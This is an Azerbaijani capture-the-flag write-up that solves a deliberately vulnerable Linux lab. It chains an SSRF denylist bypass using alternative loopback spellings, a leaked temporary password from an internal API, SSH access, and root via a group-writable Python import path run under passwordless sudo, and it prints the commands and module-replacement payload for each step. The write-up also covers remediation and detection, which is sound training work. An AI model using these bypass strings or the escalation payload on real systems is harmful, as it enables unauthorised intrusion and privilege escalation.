ATLAS-01 — 8/10 Linux CTF labının qurulması və sındırılması
Çətinlik: 8/10Platforma: LinuxTip: boot2root

Dil: Azərbaycanca · English

Spoiler xəbərdarlığı: bu tam həlldir. Əgər labı oynamağı planlaşdırırsınızsa, burada dayanın, snapshot alın və iki flag-ı tapandan sonra qayıdın.


Sahə	Dəyər
Lab	ATLAS-01
OS	Ubuntu Server 22.04 / 24.04 / 26.04
Çətinlik	8/10
Format	Boot2root (veb + Linux imtiyaz yüksəltmə)
Flag-lar	user.txt, root.txt
Şəbəkə	Host-only, təcrid olunmuş VM
Tarix	2026-12-04
Hücum zənciri	SSRF → loopback API → kredensial → SSH → sudo/sys.path → root
Qısaca: ictimai portalın "partner preview" funksiyası SSRF üçün giriş nöqtəsidir. Denylist 127.0.0.1-i bloklayır, amma 127.1-i yox; loopback API-nin /staff endpointi müvəqqəti parol sızdırır; ops istifadəçisi parolsuz sudo ilə root kimi işləyən Python helper-in import etdiyi modulu əvəz edə bilir.

1. Bu lab niyə var
Mən üç şeyi məşq etdirən kiçik bir lab istədim:

Login olmadan veb giriş nöqtəsi. İctimai saytın "partner preview" funksiyası URL-i server tərəfində açır. SQL injection yox, upload yox — sadəcə URL.
Nmap-ın görə bilmədiyi servis. Daxili inteqrasiya API-si 127.0.0.1:8081-ə bağlanıb; ona yalnız SSRF ilə çatmaq olar.
Başqa SUID binary olmayan imtiyaz yüksəltmə. Root sudo qaydası və normal istifadəçinin yaza bildiyi Python import yolu ilə gəlir.
Nəticə yığcam, amma real zəncirdir: denylist bypass, sızmış kredensial və səhv konfiqurasiya edilmiş admin helper.

Quruluş qeydləri
Portal — kiçik Python HTTP servisidir; izləmə səhifələrini və /partner/preview funksiyasını təqdim edir. Xarici ünvan yoxlaması hostname əsaslı denylist-dir.
İnteqrasiya API-si — 127.0.0.1:8081-ə bağlanmış ikinci servis. /docs, /health və /staff endpointlərini açır; sonuncusu provisioning qeydlərini qaytarır.
Health probe — /usr/local/sbin/atlas-health parolsuz sudo ilə işləyir və atlas qrupunun yaza bildiyi qovluqdan atlas_checks import edir.
lab/setup.sh təmiz Ubuntu Server quraşdırmasından VM qurur; lab/reset-vm.sh onu silir.

2. Hücum zənciri
Code block


flowchart LR
    A["Kali<br/>hücumçu"] -->|"HTTP :80"| B["Atlas portalı<br/>ictimai sayt"]
    B -->|"SSRF<br/>endpoint="| C{"Çıxış<br/>filtri"}
    C -->|"127.1 bypass"| D["Daxili API<br/>127.0.0.1:8081"]
    D -->|"/staff"| E["ops müvəqqəti parolu"]
    E -->|"SSH :22"| F["ops shell<br/>user.txt"]
    F -->|"sudo -l"| G["atlas-health<br/>NOPASSWD"]
    G -->|"yazıla bilən<br/>/opt/atlas/lib"| H["sys.path hijack"]
    H -->|"root"| I["root.txt"]

    classDef web fill:#0c2d48,stroke:#3b82f6,color:#dbeafe
    classDef pivot fill:#0b3b3b,stroke:#14b8a6,color:#ccfbf1
    classDef priv fill:#3b2a0b,stroke:#f59e0b,color:#fef3c7
    classDef root fill:#3b0d0d,stroke:#ef4444,color:#fee2e2
    class A,B,C web
    class D,E pivot
    class F priv
    class G,H priv
    class I root
ATLAS-01 hücum zənciri

3. Kəşf
Yalnız iki port açıqdır:

bash


$ nmap -p- --min-rate 5000 -T4 <TARGET_IP>
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

$ nmap -sV -sC -p22,80 <TARGET_IP>
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH (Ubuntu Linux)
80/tcp open  http    AtlasPortal/2.3
Server header-i ikinci servisi təsdiqləyir:

bash


$ curl -sI http://<TARGET_IP>/ | grep -i server
Server: AtlasPortal/2.3
Portal logistika mövzulu saytdır: yük izləmə forması, partner API səhifəsi və kiçik "Atlas Logistics" footer-i. Ən maraqlı hissə partner səhifəsidir.

4. Veb kəşfi
Adi sürətli yoxlamalar iki şey göstərir:

bash


$ curl -s http://<TARGET_IP>/robots.txt
User-agent: *
Disallow: /admin

$ curl -s -o /dev/null -w '%{http_code}\n' http://<TARGET_IP>/admin
403
/admin yalançı hədəfdir. Əsl ipucu hər səhifədə yüklənən client-side helper faylındadır:

bash


$ curl -s http://<TARGET_IP>/static/portal.js
javascript


// Atlas Portal 2.3 — client helpers
// Partner sync runs against the integration service from inside the private
// network so partners never see our egress address.

// Integration service (loopback only): http://atlas-int:8081
// TODO(infra): replace direct calls with the public gateway once ready.
Bu, 8081 portunda yalnız serverin loopback interfeysindən əlçatan olan inteqrasiya servisinin mövcud olduğunu göstərir. Kali-dən nmap skanında görünməyəcək.

İctimai /partner səhifəsi kuryer cavabını "preview" etmək üçün URL qəbul edir:

Code block


GET /partner/preview?endpoint=https://partner.example.com/api/status
Bu, klassik server-side request forgery (SSRF) giriş nöqtəsidir.

5. İlk giriş: SSRF və denylist bypass
Portal istiqaməti kiçik bir denylist ilə yoxlayır. Aşkar loopback ünvanı rədd edilir:

bash


$ curl -i -sG 'http://<TARGET_IP>/partner/preview' \
    --data-urlencode 'endpoint=http://127.0.0.1:8081/docs'
HTTP/1.1 403 Forbidden
...
Səhifə deyir ki, hədəf daxili şəbəkəyə aiddir və çıxış siyasəti ilə bloklanır. Filtr hostname sətrini yoxlayır, həll olunan ünvanı yox. Linux 127.0.0.1-in bir neçə alternativ yazılışını qəbul edir və heç biri denylist-də yoxdur:

Yazılış	Filtr nəticəsi
127.0.0.1	bloklanır
localhost	bloklanır
atlas-int	bloklanır
127.1	keçir
0	keçir
2130706433	keçir
[::ffff:127.0.0.1]	keçir
127.1 istifadə edərək:

bash


$ curl -sG 'http://<TARGET_IP>/partner/preview' \
    --data-urlencode 'endpoint=http://127.1:8081/docs'
json


{
  "service": "atlas-int",
  "version": "2.3",
  "endpoints": [
    {"path": "/health", "method": "GET", "desc": "liveness probe"},
    {"path": "/staff", "method": "GET", "desc": "staff provisioning records"},
    {"path": "/docs", "method": "GET", "desc": "this document"}
  ]
}
SSRF bypass tamamdır. Pivot artıq hostun loopback-i daxilindədir.

6. Daxili API kredensial sızdırır
/staff endpointi provisioning servisi üçün nəzərdə tutulub, lakin autentifikasiyasızdır və müvəqqəti onboarding parollarını qaytarır:

bash


$ curl -sG 'http://<TARGET_IP>/partner/preview' \
    --data-urlencode 'endpoint=http://127.1:8081/staff'
json


{
  "count": 1,
  "staff": [
    {
      "login": "ops",
      "name": "Operations deploy",
      "role": "deploy",
      "shell": "/bin/bash",
      "provisioned": "2026-11-18",
      "status": "active",
      "temp_password": "Atlas!Deploy#2026"
    }
  ],
  "note": "provisioning records — internal use only"
}
Parol lab artefaktıdır; servisin qalan hissəsi loopback-a qoyulmuş və təhlükəsiz sayılan real daxili alət kimi görünür.

7. ops kimi SSH və user flag
Host parol autentifikasiyasına icazə verir, ona görə sızmış müvəqqəti parol işləyir:

bash


$ ssh ops@<TARGET_IP>
ops@<TARGET_IP>'s password: Atlas!Deploy#2026
bash


$ id
uid=1001(ops) gid=1001(ops) groups=1001(ops),1002(atlas)

$ cat ~/user.txt
user{<your-user-flag>}
atlas əlavə qrupu sonra vacib olacaq.

8. İmtiyaz yüksəltmə: sudo + yazıla bilən Python import yolu
ops hesabının enum-u qısadır:

bash


$ sudo -l
User ops may run the following commands on <hostname>:
    (root) NOPASSWD: /usr/local/sbin/atlas-health
Helper oxunaqlıdır:

bash


$ cat /usr/local/sbin/atlas-health
python


#!/usr/bin/python3
"""Atlas platform health probe (root)."""
import json
import sys

sys.path.insert(0, "/opt/atlas/lib")
from atlas_checks import collect


def main():
    try:
        print(json.dumps(collect(), indent=2, default=str))
        return 0
    except Exception as exc:
        print(json.dumps({"ok": False, "error": str(exc)}))
        return 1


if __name__ == "__main__":
    sys.exit(main())
İki şey diqqəti çəkir:

Skript atlas_checks import etməzdən əvvəl /opt/atlas/lib-i sys.path-in önünə əlavə edir.
Qovluq atlas qrupu tərəfindən yazıla biləndir:
bash


$ ls -ld /opt/atlas/lib
drwxrwxr-x 2 root atlas 4096 ... /opt/atlas/lib

$ ls -l /opt/atlas/lib/atlas_checks.py
-rw-r--r-- 1 root root 1234 ... /opt/atlas/lib/atlas_checks.py
ops istifadəçisi atlas qrupundadır, ona görə bu qovluqda fayl yarada və silə bilər. Modul faylının özü root-a məxsusdur və yazıla bilməz, lakin qovluq icazəsi onu silib yerinə yenisini qoymaq üçün kifayətdir. Növbəti sudo /usr/local/sbin/atlas-health modulumuzu root kimi import edir; həm import, həm də sonrakı collect() çağırışı root imtiyazları ilə işləyir.

Flag-ı çap edən minimal payload:

bash


$ rm -f /opt/atlas/lib/atlas_checks.py
$ cat > /opt/atlas/lib/atlas_checks.py <<'PY'
import os

def collect():
    return {
        "host": os.uname().nodename,
        "root_flag": open("/root/root.txt").read().strip(),
    }
PY

$ sudo /usr/local/sbin/atlas-health
json


{
  "host": "<hostname>",
  "root_flag": "root{<your-root-flag>}"
}
Root. Real shell də eyni dərəcədə asandır: collect()-i os.system("/bin/bash") işlədən kodla əvəz edin və ya flag-ı oxunaqlı yerə kopyalayın. Əsas məqam import-un istifadəçi prosesində deyil, etibarlı prosesdə işləməsidir.

9. Flag-lar
setup.sh hər quraşdırmada yeni təsadüfi flag-lar yaradır. Bu placeholders-ləri öz quraşdırmanızdakı dəyərlərlə əvəz edin:

Flag	Dəyər
User flag (/home/ops/user.txt)	user{<your-user-flag>}
Root flag (/root/root.txt)	root{<your-root-flag>}
10. Kök səbəb və remediasiya
Tapıntı	Təsir	Düzəltmə
Hostname denylist-i ilə SSRF	İctimai tətbiqdən daxili servislərə çıxış	Partner host-ları üçün allowlist; DNS-i həll edin və hər IP-ni yoxlayın; loopback/private/link-local ünvanları rədd edin; redirect-ləri söndürün və ya hər addımda yenidən yoxlayın; ayrı çıxış proxy-si istifadə edin
Autentifikasiyasız loopback API kredensial qaytarır	SSH hesabı sızır	Autentifikasiya (mTLS/token); sərt fayl icazələri olan Unix socket; heç vaxt secret qaytarmayın; token-ləri rotasiya edin
SSH parol autentifikasiyası	API sızarsa kredensial replay	Açarlara üstünlük verin; parol autentifikasiyasını söndürün; MFA və mənbə IP məhdudiyyətləri əlavə edin
NOPASSWD sudo + qrup tərəfindən yazıla bilən qovluqdan import edən skript	Lokal istifadəçi → root	NOPASSWD-i silin; import qovluqlarını root-a məxsus və yazıla bilməyən vəziyyətdə saxlayın; dinamik sys.path qeydlərindən çəkinin; bütövlük monitorinqi əlavə edin
SSRF düzəlişi DNS həllindən sonra yoxlama olmalıdır. URL sətrindəki denylist alternativ IPv4 formaları, IPv4-mapped IPv6, decimal/octal təsvirlər və DNS rebinding ilə asanlıqla keçilir. URL-i parse edin, DNS-i həll edin, hər nəticəni ipaddress.ip_address ilə yoxlayın və public unicast olmayan hər şeyi rədd edin. Hər redirect addımında eyni yoxlamanı edin və ya redirect-ləri tamamilə söndürün.

Python helper üçün təhlükəsiz yanaşma: root-a məxsus, qrup və digər istifadəçilər üçün yazma icazəsi olmayan sabit modul qovluğu və istifadəçi tərəfindən yazıla bilən yerə sys.path.insert etməmək. Helper ayrı olmalıdırsa, yükləməzdən əvvəl hash dəyərini yoxlayın və ya kompilyasiya edilmiş/dəyişməz artefakt istifadə edin. python -P / PYTHONSAFEPATH=1 müdafiənin dərinliyi kimi faydalıdır, lakin açıq sys.path.insert-ə qarşı qorumur.

11. Aşkarlama imkanları
Veb qatı

/partner/preview sorğularında endpoint dəyərində 127.1, 0, 2130706433, [::ffff:, atlas-int və ya qeyri-adi tam ədəd IP-lər.
Qısa müddətdə eyni mənbədən 403-dən sonra 200.
Veb servis istifadəçisindən loopback ünvanlarına çıxış bağlantıları.
Host qatı

Autentifikasiya logunda sudo: ops : ... COMMAND=/usr/local/sbin/atlas-health.
/opt/atlas/lib altında yazma və ya silmə.
Dəyişməz olması lazım olan qovluqda Python __pycache__ dəyişiklikləri.
Auditd qaydaları:
bash


-w /opt/atlas/lib -p wa -k atlas_lib
-w /usr/local/sbin/atlas-health -p wa -k atlas_health
Proses

Adi halda health yoxlaması işlətməyən istifadəçi tərəfindən atlas-health işlədilməsi.
/root/root.txt-i oxuyan qısa müddətli python3 prosesi.
12. Öyrənilənlər
Denylist validasiya vasitəsi deyil. Filtr kanonik sətri blokladı və eyni ünvanın bütün digər yazılışlarını buraxdı. Kanonikləşdirməni həll olunduqdan sonra edin, əvvəl yox.
"Yalnız loopback" avtorizasiya sərhədi deyil. SSRF üçün loopback sadəcə başqa əlçatan şəbəkədir. Daxili API-lər autentifikasiya və ən az imtiyaz prinsipi tələb edir.
Kredensialı GET cavabına qoymayın. Müvəqqəti parol qaytaran provisioning API-si SSRF gözləyən kredensial sızmasıdır.
sudo yalnız işlətdiyi kod qədər güclüdür. Qrup tərəfindən yazıla bilən qovluqdan import edən root-a məxsus skript, əslində normal istifadəçinin düzəldə biləcəyi root skriptidir.
Kiçik zəncirlər təcrid olunmuş buqlardan daha çox öyrədir. Maraqlı hissə ayrı-ayrı qüsur deyil, yol idi: veb → loopback → kredensial → SSH → sudo → root.
13. Labı təkrar qurmaq
lab/ qovluğu labın donmuş surətini saxlayır:

Code block


lab/
├── README.md      # əhatə dairəsi, qaydalar, quraşdırma (AZ)
├── README.en.md   # eyni sənəd (EN)
├── setup.sh       # Ubuntu VM qurulumu (həlli saxlayır)
└── reset-vm.sh    # labı VM-dən silir
Qısa qurulum:

Ubuntu Server VM, 2 vCPU / 2 GB RAM, NAT + host-only adapter.
setup.sh və reset-vm.sh-i VM-ə köçürün.
VM-də köhnə lablar varsa: sudo bash reset-vm.sh.
sudo bash setup.sh, host-only IP-ni qeyd edin, snapshot alın.
Hədəfdə NAT-ı söndürün və yalnız host-only şəbəkədən hücum edin.
Lab qəsdən zəifdir. Yalnız təcrid olunmuş host-only şəbəkədə istifadə edin. İnternetə və ya sahibi olmadığınız şəbəkəyə açmayın. setup.sh tam həlli saxlayır; labı oynamaq istəyirsinizsə, iki flag-ı tapmadan onu oxumayın.

14. İstinadlar
OWASP — Server-Side Request Forgery Prevention Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html
PortSwigger — SSRF: https://portswigger.net/web-security/ssrf
Python sənədləri — sys.path initialization: https://docs.python.org/3/library/sys_path_init.html
GTFOBins: https://gtfobins.github.io/
MITRE ATT&CK — T1190 (Exploit Public-Facing Application), T1078 (Valid Accounts), T1548.003 (Sudo and Sudo Caching): https://attack.mitre.org/
15. Xəbərdarlıq və məsuliyyət
ATLAS-01 şəxsi, qəsdən zəif labdır. Burada hər şey öz VM-imdə, təcrid olunmuş host-only şəbəkədə edilib. Writeup təhsil və müdafiə mühəndisliyi üçündür. Bu texnikaları sahibi olmadığınız və ya açıq icazəniz olmayan sistemlərə qarşı istifadə etməyin.
